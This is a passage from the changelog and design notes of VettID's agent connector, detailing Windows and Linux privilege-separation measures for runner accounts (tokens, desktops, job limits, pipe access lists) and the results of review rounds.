    runner accounts** (`vtdr-<8 hex>-1` and `-2`) are allowed console
    interactive logon (the cost the owner accepted), denied RDP logon
    (`SeDenyRemoteInteractiveLogonRight`) and network logon
    (`SeDenyNetworkLogonRight`), hidden from the sign-in screen
    (`SpecialAccounts\UserList`), with random passwords kept only under
    the connector's DPAPI, never shown or logged; the batch logon right
    is not granted (not needed under B). In the probe `CreateProcessWithLogonW`
    worked with those denies and with no batch right (measured in
    vettid/vettid-agent#57, below). A runner also denied interactive logon was
    refused (error 1385). **Said plainly (README, and
    AGENT-SEPARATE-ACCOUNT §3):** a run's launcher's token has INTERACTIVE enabled, LOCAL absent and BATCH absent (measured, vettid/vettid-agent#57); the program it starts gets INTERACTIVE as deny-only, which
    closes Windows' default DCOM launch for "Interactive User" servers
    (a cross-session path to the member's session) and anything else
    granted to Interactive users, but not a COM class whose launch
    permission grants Authenticated Users, Everyone or Users (measured,
    below). A leaked runner password, used at the
    console or with `runas`, reaches what any standard local account
    reaches, the pairing's shares, and the secrets and processes of runs
    in progress for that account; it does not reach the connector's
    keys, and keeping the runner's processes alive keeps the slot out of
    use (it fails secure). The logon audit is documented to show type 2
    logons for runs (not measured). Denying network logon also blocks
    loopback NTLM as the runner (`\\localhost` shares, WMI over the
    network). Each run gets its own desktop (A3.10c), and `lpDesktop` is
    never null; the null-desktop behavior (it would add the run's logon
    SID to the connector's desktop access list) is documented, not
    measured. **Fix round after two blind reviews (NOT READY), the
    lead's calls marked:** (1) A3.10c's launcher is started with
    `CreateProcessWithLogonW`, not `CreateProcessAsUser`; (2) **the
    two-stage start (the lead's call):** the service starts the launcher
    through `CreateProcessWithLogonW`; the launcher, as the runner,
    holds `cwd`, builds a restricted token from its own (every
    privilege removed but `SeChangeNotifyPrivilege`, INTERACTIVE
    deny-only) and starts the program on it with `CreateProcessAsUser`,
    in the same job, reports the ids and the image identity and exits, and the service checks the image and resumes the program
    (A3.10c, §4.9, note §3); §4.9's `AccessCheck` uses the program's
    token; (3) **window station (the lead's call):** a per-run
    desktop in the service's window station with an entry for the
    runner on that station (measured, below; a per-run window station
    cannot be created); (4)
    INTERACTIVE and (5) the leaked-password statement are made accurate
    (above); (6) **runner rights (the lead's call):** `install` grants
    `SeInteractiveLogonRight` explicitly and checks the effective right,
    no batch right, password never expires, random passwords that meet
    the local complexity policy, the lockout stated, and a NEW §11 text
    "The run account could not sign in" by errno; (7) every handle the
    connector creates is non-inheritable, with a test; (8) the service's
    self-check also refuses if its account is in Administrators or any
    group beyond the defaults; (9) type 2 audits, `STARTF_USESTDHANDLES`, breakaway refused, the errno
    mapping, the no-batch shape and the Windows 10 and 11 client SKUs
    are requirements or documented, not measured (the exact-set
    self-check fails closed if a SKU adds a privilege). The
virtual account's profile stays "in use" for over a minute after the
    service is deleted, so the uninstaller (A5.5) retries later or says
    so. A3.10a (8) is unchanged. §4.2, A3.10b, A3.10c, A5.5, §11 and
    the "What blocks what" row of A3.10b change to match; the 0.1.17 text
    below is history. AGENT-SEPARATE-ACCOUNT 0.1.3 changes with it.
    **Measured by vettid/vettid-agent#57 (at 68794ee, windows-2025,
    every value asserted), which replaces the "to be measured" marks
    above:** (a) **Window station:** the connector's virtual account
    cannot create a window station (access denied; a create with a null
    name returns the service's own). Each run gets **its own desktop in
    the service's window station**. The runner's entry on that station
    is **0x20060** (READ_CONTROL, WINSTA_ACCESSGLOBALATOMS,
    WINSTA_EXITWINDOWS), the measured minimum (0x37F, 0x2003A and
    0x2005A fail), removed after the run. It is never 0xF037F, which
    would give WRITE_DAC and WRITE_OWNER on the shared station.
    `lpDesktop` is never null. The per-run window station option is
    removed. (b) **The job's UI limits are mandatory,** set before the
    resume, with no breakaway: HANDLES, GLOBALATOMS, DESKTOP,
    READCLIPBOARD, WRITECLIPBOARD, EXITWINDOWS, SYSTEMPARAMETERS and
    DISPLAYSETTINGS. Measured: CreateDesktop is denied only with them,
    and global atoms are separate only with them. A run whose limits
    cannot be set is refused. The service cannot end a program without
    the job (measured), so a run without its job is refused. (c) **The
    start, in order:** the service starts the launcher with
    `CreateProcessWithLogonW`, `dwLogonFlags` 0, `CREATE_NO_WINDOW`
    (seclogon refuses `DETACHED_PROCESS` for it), its own desktop,
    suspended, into the run's kill-on-close job (one job per run), then resumes it. The
    launcher **locks its own token and process**: their access lists
    become SYSTEM full plus OWNER RIGHTS with only TOKEN_QUERY (token)
    and SYNCHRONIZE and QUERY_LIMITED_INFORMATION (process); the token
    is owned by the runner, so OWNER RIGHTS applies to it. Measured:
    without the lock the program can open the launcher's process
    (VM_WRITE, CREATE_THREAD, WRITE_DAC) and token (DUPLICATE,
    IMPERSONATE, READ_CONTROL, WRITE_DAC, WRITE_OWNER) and copy a token
    with INTERACTIVE enabled, even after the launcher has exited and the
    service has closed its handles to it (something keeps the dead
    launcher's object alive; it is not a conhost, and the holder is
    unknown). With the lock every open is refused, so **the lock is
    required.** The launcher then opens and holds `cwd` as before,
    builds a restricted token from its own (every privilege removed but
    `SeChangeNotifyPrivilege`; INTERACTIVE deny-only; LOCAL is absent
    on the run's desktop, so no LOCAL step is needed) and starts the
    program with `CreateProcessAsUser`: suspended, `DETACHED_PROCESS`,
    its standard handles only (`PROC_THREAD_ATTRIBUTE_HANDLE_LIST`), in
    the held folder. The program token's default access list also gives
    the service's SID SYNCHRONIZE, QUERY_LIMITED_INFORMATION and
    TERMINATE (0x101001), and the launcher sets the program thread's
    access list to give the service SYNCHRONIZE, QUERY_LIMITED and
    THREAD_SUSPEND_RESUME (not through the default list, since 0x2 on a
    process is CREATE_THREAD). The launcher reports the program's
    process and thread ids to the service and **exits**. The service
    waits for the launcher's exit, closes its handles to it, and
    **waits until the job's process list is exactly the program** (so
    the belt for the launcher's conhost, which with `CREATE_NO_WINDOW` would run with an unlocked token; the GUI-subsystem launcher of the 0.1.19 erratum has none). It checks `GetProcessIdOfThread` against the process id,
    `IsProcessInJob`, and the program's image
    (`QueryFullProcessImageNameW`, measured possible) against the pinned
    file. Only then does it resume the program. **Output:** the service
    creates the standard pipes and passes them through the launcher's standard handles to the program (measured by vettid/vettid-agent#60: the service creates them non-inheritable and passes them with `STARTF_USESTDHANDLES` to `CreateProcessWithLogonW`; they arrive at the launcher as inheritable handles either way, and the launcher passes them in the program's handle list; output from the launcher and the program reaches the service after the launcher exits); with `DETACHED_PROCESS` there is no
    console, and no conhost exists while the program runs (measured: the
    job holds only the program). (d) **DCOM:** with INTERACTIVE
    deny-only, a class with the machine's default launch permission is
    refused (0x80070005). A class whose launch permission grants
    Authenticated Users (or Everyone or Users) passes the launch check (0x80080005, measured); treat it as launchable, as the Interactive User. This is said plainly in the
    README and the note. (e) **Real tools** run as the program: git,
    node, npm (through `cmd.exe`), ssh and python. (f) **Runner logon
    errors:** console denied 1385; password must change 1907 (the
    "never expires" flag overrides it); seclogon Disabled 1058. The
    explicit `SeInteractiveLogonRight` grant is not strictly needed on a
    default image (Users holds it); the grant and the check of the
    effective right stay, for hardened machines. (g) **Gaps:** window
    messages between processes on the run's desktop are untried (low
    risk: a detached program has no peer window in its job, and other
    desktops are out of reach); the holder of the dead launcher's object
    is unknown, and the lock protects regardless; the program can read the launcher's token groups through TOKEN_QUERY (inferred from the lock's grant, not measured), which is information only. **Second review round (two more blind reviewers, NOT READY; the lead's calls marked):** (1) the launcher's token is INTERACTIVE enabled, LOCAL absent and BATCH absent (measured, vettid/vettid-agent#57), where the text said INTERACTIVE and LOCAL; (2) that the service's pipes: non-inheritable, passed with `STARTF_USESTDHANDLES`, they reach the launcher as inheritable handles and the program through its handle list (measured by vettid/vettid-agent#60); (3) **The launcher's conhost (0.1.19; measured by vettid/vettid-agent#60 at 380958b, windows-2025, asserted):** with `CREATE_NO_WINDOW` the launcher has a conhost, and it holds an INTERACTIVE-enabled copy of the unlocked token (measured). It was gone by the time the program ran in every run, but that depends on timing, not a guarantee. **Design (the lead's call):** the launcher is a **GUI-subsystem executable, built with `-ldflags -H=windowsgui`** (not a patched binary, which would break an Authenticode signature). It has no console and no conhost (measured with an equivalent subsystem-2 binary), and the lock, the handoff, the resume, the output and the report work the same (measured). `CREATE_NO_WINDOW` is ignored for a GUI image, so nothing relies on it. Fallbacks, if ever needed: `FreeConsole` ends the conhost at once (measured), or the launcher locks the conhost's process and token (measured). **The belt (keep):** the service resumes the program only once the job's process list is exactly the program. (4) **Failure handling (the lead's call):** the launcher never starts the program unless the lock, the default access list and the thread's access list all succeeded, and it reports each result. On any failure, or on a timeout, the service closes the job (which kills everything in it), removes the station entry and the desktop, and refuses the run with the NEW §11 text "The program could not be started safely (<step>)."; `status` and the Event Log name the step. The failures covered: the lock or an access list failing; the restricted token or `CreateProcessAsUser` failing; the launcher exiting without a report; ids that fail `GetProcessIdOfThread`, `IsProcessInJob` or the image check; the job not coming down to exactly the program within 5 s; `ResumeThread` returning a count other than 1. Then the slot goes through its usual cleanup. **The setup steps before the launcher starts (the lead's call):** the desktop, the station entry, the report pipe (its creation, or a client process id that is not the launcher's), the output pipes, and the job with its assignment and its UI limits. A failure in any of them refuses the run with the same NEW text, naming the step, and whatever was made is removed. If removing the 0x20060 station entry or closing the desktop after a run fails, the slot stays out of use and `status` names it. (5) **The report channel (the lead's call, with the tightening; only the content and the two refusals were measured, by vettid/vettid-agent#60 at 380958b):** a per-run named pipe the service creates before the launcher starts: a random name of at least 48 bits, `FILE_FLAG_FIRST_PIPE_INSTANCE`, one instance, `PIPE_REJECT_REMOTE_CLIENTS`; its name is on the launcher's command line. Its access list grants the service and that runner only, the runner with write-only rights (no `FILE_CREATE_PIPE_INSTANCE`, 0x4). The service checks that `GetNamedPipeClientProcessId` equals the launcher's process id, and the launcher opens the pipe with exactly `FILE_WRITE_DATA|SYNCHRONIZE` and `SECURITY_SQOS_PRESENT|SECURITY_IDENTIFICATION`, never `GENERIC_WRITE`: on a pipe GENERIC_WRITE includes 0x4 (FILE_APPEND_DATA, the same bit as `FILE_CREATE_PIPE_INSTANCE`), which the runner's entry withholds, so the open would be refused. The 48-bit name, the one instance, the write-only runner entry, the `GetNamedPipeClientProcessId` check and the SQOS flags are the lead's design, not measured. The launcher reports through it the `cwd` final path and whether it is listable, the lock's result, and the program's process and thread ids (these four measured), and the read-only `AccessCheck` result and the image's volume serial number and file index (§4.9; design, not measured). Another runner and a plain local user are refused both read and write (measured). The report is a claim: the service verifies the ids through the job, `GetProcessIdOfThread`, the creation time and the image. The standard handles are the program's alone. (6) DCOM: a class granting Authenticated Users passes the launch check (0x80080005, measured); treat it as launchable, as the Interactive User; the README says "can be launched" and names the groups; (7) **Order in the launcher (0.1.19, second review round):** after the lock, `OpenProcessToken` on itself is denied (measured by vettid/vettid-agent#60), so it opens its token handle, with the rights `CreateRestrictedToken` needs, **before** the lock and builds the program's restricted token from that handle (measured: INTERACTIVE deny-only, `SeChangeNotifyPrivilege` only). (8) the denies are re-checked only by the elevated `status` and at install and upgrade (an administrator can read LSA rights; the service, with ChangeNotify only, cannot: `LsaEnumerateAccountRights` returns STATUS_ACCESS_DENIED, 0xC0000022, measured by vettid/vettid-agent#60; not measured: a network-logon attempt with the runner's password should fail with 1385, and RDP denial cannot be checked that way); (9) The per-run desktop's access list is SYSTEM, the service's SID, and that runner's SID, with the runner's entry exactly 0x83 (DESKTOP_READOBJECTS, DESKTOP_CREATEWINDOW and DESKTOP_WRITEOBJECTS; measured by vettid/vettid-agent#60 at 380958b as the narrowest that lets user32 and ole32 initialize: without READOBJECTS or WRITEOBJECTS user32 fails, and without CREATEWINDOW ole32 is refused; no standard right is needed, and HOOKCONTROL, JOURNALRECORD, JOURNALPLAYBACK, ENUMERATE, CREATEMENU and SWITCHDESKTOP are never granted). The desktop is closed after the run, and the connector creates no windows on the shared station. (10) Smaller: the §4.9 check uses the program's token, including the 0.1.17 text of A3.10c; of §4.9's two image checks the service's own read decides and the launcher's is a pre-check; the fix-round item (2) says the service resumes the program, not the launcher; the A3.10b self-check's default groups are still to be read (not read by step 3 of vettid/vettid-agent#60); "the sign-in log shows a console sign-in for each run" is documented, not measured; one kill-on-close job per run; The default list (0x101001 to the service) also applies to objects the program creates without an access list; that is harmless. Nothing is built
    **Measured by vettid/vettid-agent#60 (at 380958b, windows-2025, all
    asserted):** (1) the launcher's conhost: with `CREATE_NO_WINDOW` it
    holds an INTERACTIVE-enabled copy of the unlocked token; it was gone
    by the time the program ran in every run, which depends on timing
    and is no guarantee. **Design (the lead's call):** the launcher is a
    GUI-subsystem executable built with `-ldflags -H=windowsgui` (not a
    patched binary, which would break an Authenticode signature); it has
    no conhost (measured with an equivalent subsystem-2 binary), and the
    lock, handoff, resume, output and report work the same;
    `CREATE_NO_WINDOW` is ignored for it. Fallbacks: `FreeConsole` ends
    the conhost at once, or the launcher locks its process and token
    (both measured). The belt stays: the service resumes only once the
    job's process list is exactly the program. (2) Output pipes: the
    service creates the program's standard pipes non-inheritable and
    passes them with `STARTF_USESTDHANDLES`; they reach the launcher as
    inheritable handles either way, the launcher passes them in the
    program's handle list, and output from both reaches the service
    after the launcher exits. (3) Report pipe (tightened, the lead's call; the design is not measured, only the content and the two refusals): a random name of at least 48 bits, first instance, one
    instance, remote clients rejected; its access list gives the service
    and that runner only, the runner write-only (no
    `FILE_CREATE_PIPE_INSTANCE`, 0x4); the service checks
    `GetNamedPipeClientProcessId` against the launcher's id; the launcher
    opens it with `SECURITY_SQOS_PRESENT|SECURITY_IDENTIFICATION`; it
    carries the `cwd` final path, whether it is listable, the lock's result, the program's process and thread ids (these four measured), and the read-only AccessCheck result and the image's volume serial and file index (design); another
    runner and a plain local user are refused read and write (measured);
    the report is a claim the service verifies. (4) Order: after the
    lock, `OpenProcessToken` on itself is denied, so the launcher opens
    its token handle before the lock and builds the restricted token from
    it. (5) The deny re-check: the service, with ChangeNotify only,
    cannot read the runners' rights (`LsaEnumerateAccountRights` returns
    STATUS_ACCESS_DENIED, 0xC0000022), so the RDP and network-logon
    denies are re-checked only by the elevated `status` and at
    install and upgrade, not at each run. (6) The virtual account's
    default groups were not read by step 3: still to be read. (7) The desktop's own access mask is measured (at 380958b): the runner's entry is exactly 0x83 (DESKTOP_READOBJECTS, DESKTOP_CREATEWINDOW and DESKTOP_WRITEOBJECTS), the narrowest that lets user32 and ole32 initialize; the body has it. (8) Gaps, unchanged: the
    holder of the dead launcher's process object is unknown, and window
    messages are untried.
  - 0.1.18: 2026-11-21. The A5.6 row and the related list name
    AGENT-LINUX-RUNTIME (draft), the Linux design of the separate-account
    mode, reviewed before the run helper's and the key sealing's code.
    §4.9: on Linux 6.3 and later the connector also seals the program's
    memory file with `F_SEAL_EXEC` before `F_SEAL_SEAL` (the lead's call),
    which the run helper requires there (AGENT-LINUX-RUNTIME §7). Nothing
    else changes
  - 0.1.17: 2026-11-21, with VAULT-MESSAGING 0.93.0, ANDROID-PLAN
    0.1.135 and IOS-PLAN 0.1.78. Nothing here is built. The wire and
    plan side of AGENT-SEPARATE-ACCOUNT §6 for the owner's Q1 a and
    Q9 a (card GC #15810; the cards that follow are #15811 vault,
    #15812 Android, #15813 iOS, #15814 `share` on Windows, #15815
    hardened profiles, #15816 files in and out, #15817 macOS). §4.1:
    the vault code `cwd_not_allowed` (VAULT-MESSAGING 0.93.0, body
    `{where, path}`) with its NEW §11 text, and the stub's codes
    `service_not_running` and `versions_differ`. §4.1's `leash.run_with_secret`
    gains `inputs?` and `output?`. §6: new AV12 (§7.1), AA9 (§7.2),
    A3.10d (files in and out), A3.10e (hardened profiles) and A5.5a
    (`share`, Windows), and the "What blocks what" rows. AG14's "Not
    yet carded" now says what is carded and what is not (macOS is
    carded as #15817; its pieces still wait on A5.4). §4.7: `share` is
    card #15814. §11: NEW texts for `cwd_not_allowed` and for files
    not copied back; the "No service" and "Versions differ" texts gain
    their codes. **A3.10a erratum, the lead's calls (GC #15835):** the
    display-name flag is renamed `--label`; the pipe's name lives in
    `%ProgramData%\VettID\agent\<n>.json`; the service SID is
    computed from the service name; pairing names match
    `^[a-z0-9][a-z0-9-]{0,31}$`; a stub without a service, or on a
    version mismatch, serves MCP itself and answers every tool with the
    approved texts under the codes `service_not_running` and
    `versions_differ`; the member's pipe ACE is 0x120083. **Changed
    from 0.1.16:** A3.10a said a stub whose channel is missing answers
    "any tool" with the "No service" text and that a version mismatch
    is "refused with the NEW text"; it now says how (the stub serves
    MCP and answers each tool call with the code), and the pipe's
    rights read 0x120083 in place of the earlier wording, which no
    longer stands in the A3.10a row (the same data rights plus
    `READ_CONTROL`, `SYNCHRONIZE` and `FILE_READ_ATTRIBUTES`, which a
    client needs)
    **Fix round after the blind reviews (the lead's calls marked):**
    `share` is for `cwd` only, files in and out need only the binding
    entry (note §6: the stub moves the files; A3.10d, §4.1, §11,
    "What blocks what"); no nested `folders` entries (the vault
    refuses them, VAULT-MESSAGING 0.93.0), and the connector resolves
    a `cwd`'s final path from an open handle and runs in that same
    handle's path (§4.9); a capable vault (the lead's call; S10
    rejected a capability list, so none is added): from VAULT-MESSAGING
    0.93.0 every catalog entry for an item with a run way carries
    `folders` (empty when none), and the connector sends `inputs`,
    `output`, a member-folder `cwd` or an omitted `cwd` only for an item
    whose entry has it, otherwise answers `vault_too_old` for those and
    keeps sending a `work/` `cwd`; it stops sending one once the entry
    has `folders` (§4.9 "The directory" is rewritten);
    the service, not the stub, enforces the file caps and approved
    sizes, checks outputs on opened handles after every runner process
    is gone, and checks the binding again at copy-back (§4.9, A3.10d);
    the OS account names come from a short hash of the pairing name,
    Windows `vtdc-<8 hex>` and `vtdr-<8 hex>-1`/`-2`, Linux
    `vettid-c-<8 hex>` and `vettid-r-<8 hex>-1`/`-2`, with reserved
    Windows names refused for pairing names (A3.10a, A3.10c, A5.5,
    A5.6); A3.10b's local-user fallback keeps the service SID as the
    pipe's owner; `approval.pending`, `pending.list`, `leash.list_available`
    and the run result gain their members (§4.1); the connector refuses
    a `\` in a POSIX path (§4.9); the stub opens the pipe with exactly
    0x120083 (winio `DialPipeAccess`) and the Administrators entry is the
    same (A3.10a); `%ProgramData%\VettID\agent` is made
    administrator-owned and not member-writable, and a refused
    configuration has a code and text (A3.10a, §11); `VETTID_IN` and
    `VETTID_OUT` (§4.9); `pair --name <n>` selects the pairing in the
    separate-account mode and `--label <text>` is the name the phone
    shows, the old display flag (A3.10a, §11). The owner's decision a on #15847 (GC #15855): "Read only" is enforced
    for the folder a run starts in, by the service, which refuses a run
    whose `cwd` matches an entry with `write: false` while the pairing's
    share grants that folder write (§4.9, A5.5a, A3.10d, §11); and a run
    can reach every folder shared with the pairing (said plainly in §4.9,
    A5.5a and the README text). The owner's decision a on #15848 (GC #15856): every run with a member
    working folder, input files or an output folder is referred to the
    phone, whatever the item's "ask each time" setting says; moving
    files-only runs to the item's own setting later needs no wire
    change (A3.10d). **A5.5's installer** (the lead's call, from the
    agent#52 blind pair) refuses when UAC is off (`EnableLUA=0`) or the
    member is the built-in Administrator (RID 500), and refuses when the
    member is in Administrators (owner decision a, GC #15862: the mode
    needs a standard member account, since known UAC bypasses let a
    program in an administrator account elevate without a prompt); the
    service repeats the `EnableLUA` and RID 500 check when it judges a
    client elevated and refuses `pair`, `forget` and `share` if either
    holds, and (the lead's call) refuses tools to a member whose token
    holds Administrators, enabled or deny-only, so a member added to
    Administrators after install is caught; the README says so.
    **Last round (the lead's calls):** the runner, not the service, opens and
    holds `cwd` and the service decides on the path it reports (§4.9, A3.10c);
    a read-only entry is also refused when the runner's token is granted write
    on the folder, and `share` without `--write` adds an inherited deny for the
    runners (A5.5a); the catalog is read in the current vault session, before
    a run when no entry is held, and a refused `work/` `cwd` is retried once
    without it; `reason` on a not-copied output; `VETTID_IN`/`VETTID_OUT`
    refused in a binding's `env` list
  - 0.1.16: 2026-11-21, the follow-ups of AGENT-SEPARATE-ACCOUNT (0.1.1,
    approved by the owner 2026-11-05, option c, thread
    01M6PDSRYVSZW19F68VE55KWSA; §10 of the note), never written in
    until now. The owner directed the mode to be built on 2026-11-21
    (GC #15754) and approved the cards in plan #993: #15755 (this
    change), #15756 (A3.10a), #15757 (A3.10b), #15758 (A3.10c), #15759
    (A5.5) and #15760 (A5.6). Nothing here is built. New decision AG14
    (§2); AG10 stays withdrawn. AG1a gains the exception for the stub,
    the service, their local channel and the vault reached while no
    client runs; AG3 gains the keys under the connector's account per
    platform; AG4 gains the mode's platform order. §4.1: the code
    `separate_account_required`. §4.2: keys in this mode. §4.6:
    catching up in the service. §4.7: "never listens" gains the local
    channel, and the POSIX run helper and the elevated `pair`, `forget`
    and `share` are named (these two sentences change what 0.1.15's
    "runs as root or SYSTEM" could be read to mean). §4.8: the dev
    stack runs the service under test accounts. §4.9: runs and proxies
    only in this mode, under a runner account; `--run-path` checked
    against the member's and the runner's accounts (npm tools for runs
    in an admin-only folder, GC #15751, #15763); fresh `HOME`,
    `USERPROFILE`, `APPDATA` and temporary folders, the profile never
    loaded; "when the connector exits, it kills its runs" read as the
    service's life; the Developer Mode and symbolic-link rule for batch
    files no longer decides npm tools in this mode; "A separate account
    is the only full protection" now names the plan instead of "until
    it is built". §6: new A3.10a, A3.10b and A3.10c after A3.9, new A5.5
    (Windows installer and uninstaller) and A5.6 (Linux service, runners
    and installer), the A3 and A5 status lines, and A3.8b and A3.9 start
    only after A5.5 (owner edits #1002, #1003 applied 2026-11-21). "What blocks
    what" gains the new rows. §11: NEW texts of the note's §8. Changed
    0.1.15 statements: §4.7's "runs as root or SYSTEM", §4.9's "Until it
    is built, the README says so plainly", and the A3 status line's
    "A3.7, A3.8b and A3.9 are not built" (A3.10 added). AG1a's "no
    daemon, no local socket" holds for the same-account connector
    only. After the blind reviews and the lead's decisions: AG14 lists
    what is not yet carded (the macOS runtime pieces, Q1's folders and
    `share`, Q8's hardened profiles and pinned control files, Q9's files
    in and out; `share` is out of A5.5, A5.6 and §4.7, and
    `cwd_not_allowed` comes with Q1) and no longer says A5.6 gates
    A3.8b and A3.9 (it gates Linux runs only). The lead's stop rule: the
    on-demand service stays up while a run is in flight (a referred run
    still waiting for approval counts) or a run's answer is kept (AG1a,
    §4.6, §4.9, A3.10b, with its test). Linux keys: the elevated `pair`
    generates the data key and seals it as the systemd credential, a
    key-handling change with its own independent review (§4.2, AG3,
    A5.6; no TPM 2.0: the host key only with `--no-tpm`, owner c on GC #15786); the Wipe in the mode
    (the service cannot delete its sealed credential or keychain item;
    the elevated `forget` does; AG12, §4.2); macOS keys subject to A5.4's
    keychain check. A5.6 brought up to A5.5 (member and unique names, the
    configuration file and `--run-path` check, the runner-account refusal,
    version exchange, logs, restart limit, resume, README items,
    uninstaller overwriting the state file (Windows changed in 0.1.35),
    `--upgrade`) with slot
    cleanup of `/tmp`, `/var/tmp`, `/dev/shm` and cron, `at` and systemd
    user timers. The refusal when the connector account (A3.10b) or a
    runner account (A3.10c) is the member's or an administrator's.
    Channel rules (the lead's call, A3.10a, A3.10b, A5.5, A5.6): `pair`
    and `forget` only from an elevated administrator's token (Windows) or
    peer uid 0 (Linux); every client (the stub, `pair`, `status`,
    `forget`) opens the pipe at identification level and checks the
    server's owner SID; no path or configuration from the stub; which
    text is which without the service. A5.5: the member gets
    `SERVICE_START` and `SERVICE_QUERY_STATUS` only; `install --upgrade`
    (also A5.6). §4.7's elevated list (`install`, `pair`, `forget`, the
    uninstaller, upgrades, macOS's `postinstall`, the POSIX run helper).
    §4.9: the operator's flags, the run's own directory and the pin's
    "does not cover" paragraph reconciled with the mode; the Developer
    Mode reason and "the full answer" follow the owner's a on GC
    #15787: in this mode every program, pinned or not, must sit in an
    administrator-only folder.
    §11: the README text is rewritten for the mode (the same-account
    connector is still run as a normal user; the false sentences about a
    program running as you reading a run's secret, and "your own settings
    files", are dropped; an administrator's `npm install -g` warning);
    the texts reworded (`separate_account_required` by platform, "No
    service", "Versions differ", `pair --name`), and NEW texts for a slot
    out of use, a stub given the old flags and the mode's run-path
    wording. "What blocks what": macOS runs also need A5.6's socket end
    and helper design and the uncarded macOS pieces. "(owner edit
    requested, plan #993)" reads "owner edits #1002, #1003 applied
    2026-11-21". Last round, with AGENT-SEPARATE-ACCOUNT 0.1.2: the
    Windows folder check is the owner and the ACL together (owner must
    be Administrators, SYSTEM or TrustedInstaller, or an OWNER RIGHTS ACE
    removes the owner's rights; the 0.1.15 rights per level; inherit-only
    ACEs not counted; no service-SID exemption; an A3.10c test); the
    pin fallback does not apply in the mode (GC #15787); the channel
    admits an elevated administrator or root only for `pair`, `forget`
    and `status`, never tools (AG1a, §4.7, A3.10a, A5.6, tests); A3.10a's
    without-service split is the lead's call; A5.6 gains the
    every-program rule, the client-side socket checks and the split
    test; `--no-tpm` (GC #15786 c: §4.2 sentence fixed, four NEW §11
    texts); a slot out of use is answered with its own text, not "Two
    programs are already running"; A5.5's uninstaller no longer lists
    shares' ACL entries; the README's npm advice per platform; the
    macOS `--run-path` check must read ACLs
  - 0.1.15: erratum, 2026-11-21, with VAULT-MESSAGING 0.92.1: as built
    in vettid-agent #48 (ask again after a withheld answer) and #42
    (A3.8a). §4.1: the connector's codes `withheld` and
    `argument_not_allowed`. §4.4 (0.1.13 and 0.1.14 said §4.3): the
    marker is checked first for every op, `withheld` other than `true`
    is `protocol_error`, a `null` value is no longer "no stored value",
    the connector asks again once (`AskAgain = 1`, chosen) and a second
    copy ends with `withheld`. §4.9: Windows batch files run through
    `cmd.exe` with the settled refused set (owner decision b, GC
    #14880), held and bound to the file; an extensionless path with a
    `.cmd` beside it runs that `.cmd`; the Linux cap and ELF-only
    rule; the pin of a batch file covers the batch file only, not the
    `node` and `node_modules` an npm shim runs (the lead's a on GC
    #15388; the owner sees it at this erratum's merge). A3 status and
    A3.8a's acceptance. §11: two NEW texts replace "Batch file", NEW
    "Answer lost", and "Not a program" names .cmd and .bat. Also as
    built in vettid-agent #51 (owner decisions b, a and a, GC #15715,
    #15728, #15742): the batch file's path and working folder and the
    copied account variables may hold non-ASCII unless this system's
    code page turns a character into a refused byte, `\`, `/` or `:`;
    `HOMEPATH=\` allowed; `PATH`/`TEMP`/`TMP` get the code-page part;
    a drive root refused as a run path; the manifest guard. A3.8a is
    the `internal/run` package; the tool, its flags, the `item.run` send
    and A3.8a's dev-stack checks move to A3.8b. NTFS rename result
    recorded; AA8's launcher wording is owed
  - 0.1.14: 2026-11-20, with VAULT-MESSAGING 0.92.0 (owner decisions a,
    GC #15273 and #15274). §4.3: a cached copy carries `withheld: true`,
    which the connector treats as "ask again as a new request"; the
    field-without-`value` rule stays as a backstop (both to be built).
    §4.9: a run answer with `withheld: true` starts nothing. AA8 and
    §11 "Proxy in Approvals": a proxy's approval shows
    `approval.pending`'s `proxy` member, Deny only without it
  - 0.1.13: erratum, 2026-11-20, with VAULT-MESSAGING 0.91.1. §4.5
    "Marks learned outside the sets": as built in vettid-agent #43 (the
    lead's a2 in GC thread #996, replacing the 2026-11-05 rule), only a
    `leash.status.get` answer marks a grant dead (`not_found`) or the
    agent suspended (`forbidden`); an `agent.request` `forbidden` names
    no grant and only asks for a fresh list at once. §7.1 AV1: the
    `Config.PersistBatch` follow-up (vettid-vault #283), which
    vettid-agent #46 uses; A2.2's save-before-ack rule says so. AV7 to
    AV11 carry "Built" notes with their vettid-vault pull requests
    (AV9 to AV11 are not yet in a staging release); A3's status line
    names A3.5 (#43). §4.9: the vault refuses a `~` in a program's last
    element and flags launchers and evaluators (owner decision a, GC
    #14596); and the owner's decision b on GC #14880 for the connector:
    a `.cmd` or `.bat` run is to be allowed with `cmd.exe`
    metacharacters in its arguments refused, fail closed, replacing
    the outright refusal once built (a card after A3.8a). §4.3: an
    `item.get` retransmission can now get a copy without values
    (VAULT-MESSAGING 0.91.1; withheld notes an open owner point);
    `item.run` and
    `item.proxy` answers without `value`, and an `item.get` field
    without `value`, mean "ask again"
  - 0.1.12: erratum, 2026-11-19, with VAULT-MESSAGING 0.91.0 (AV9 and
    AV10 as built, vettid/vettid-vault#270 to #275). §4.9: a connector
    sends a cleaned absolute path for `program` and `cwd`: no trailing
    separator, no `:` in any element, at most 4,096 bytes, no control,
    Cf, Zl or Zp character. No other change
  - 0.1.11: 2026-11-05, the owner's request in the implementing session
    (after the lead's summary, thread 01M6PJT84B0Z9DK24SPAVDDK71): macOS
    signing for the separate-account mode (AGENT-SEPARATE-ACCOUNT,
    vettid.org #539; the owner's Q4 c: macOS runs and proxies wait for
    signed builds). New A5.4: a signed, notarized installer package, with
    every executable signed under the hardened runtime, the run helper
    included, the per-pairing setup by `install`, the uninstaller, and an
    early check of the daemon's keychain. §8 item 3
    gains the Developer ID Installer certificate. "What blocks what"
    gains A5.4. No protocol change
  - 0.1.10: erratum, 2026-11-05, with VAULT-MESSAGING 0.85.3: the
    connector decisions for A3.5 and A3.7 to A3.9. The lead's answers of
    2026-11-05 to the implementing agent's questions (Q2 to Q7: the
    order of grant sets, an old vault, `check_status` for a reveal,
    referred runs and proxies, run details, proxy details). The owner's
    decisions of 2026-11-05: the old-vault notice (option a);
    `--run-path` refuses at startup a directory that the connector's
    user can change (option a), or that sits below a folder that user
    could replace; a bound program's
    content is pinned by its SHA-256 in the item's binding (option b,
    which adds to the first choice, a program that only an administrator
    can change: that check stays for a program with no pin yet); and a program's variables are an
    allowlist in that binding (option a). §4.9 now says how the
    connector runs exactly the file it hashed on each platform (and
    where macOS falls short), and what the pin does not cover. The
    owner's further decisions of 2026-11-05 (thread
    01M6PFQMMSQT0HWGDRGENKZ2Q0): NTFS or ReFS fixed local drives only;
    `#!` scripts refused as bound programs, for now; the extra refused
    names (pager and editor, the askpass pair, `GOFLAGS`,
    `RUSTC_WRAPPER`, proxy and certificate names); the folder-below rule
    for `--run-path`; and the refused names apply to a request's `env`
    and a binding, not to the operator's `--run-env`. The pin is the
